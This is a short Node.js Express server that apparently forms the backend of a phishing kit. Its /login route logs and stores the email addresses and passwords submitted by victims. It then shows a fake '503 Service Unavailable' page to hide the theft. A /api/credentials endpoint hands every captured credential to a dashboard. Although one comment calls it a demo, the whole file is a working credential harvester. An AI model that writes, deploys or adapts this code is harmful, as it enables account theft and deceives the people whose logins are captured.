const express = require('express');
const bodyParser = require('body-parser');
const path = require('path');
const app = express();
const port = process.env.PORT || 3000;

// Middleware
app.use(bodyParser.urlencoded({ extended: true }));
app.use(express.static('public'));

// In-memory storage for credentials
const capturedCredentials = [];

// Login route
app.post('/login', (req, res) => {
    const { email, password } = req.body;
    console.log(`Captured: Email=${email}, Password=${password}`);

    capturedCredentials.push({
        email,
        password,
        timestamp: new Date().toISOString()
    });

    // Simulate a delay and then redirect or show error
    setTimeout(() => {
        // Redirect to a fake error page or similar to keep it simple, 
        // or back to the login page with an error. 
        // For this demo, let's just send a simple HTML response mimicking a generic error.
        res.send(`
            <html>
                <head><title>Service Unavailable</title></head>
                <body style="font-family: Arial, sans-serif; text-align: center; margin-top: 50px;">
                    <h1>503 Service Unavailable</h1>
                    <p>The server is temporarily busy. Please try again later.</p>
                </body>
            </html>
        `);
    }, 1000);
});

// API to get credentials (for dashboard)
app.get('/api/credentials', (req, res) => {
    res.json(capturedCredentials);
});

app.listen(port, () => {
    console.log(`Server running at http://localhost:${port}`);
});
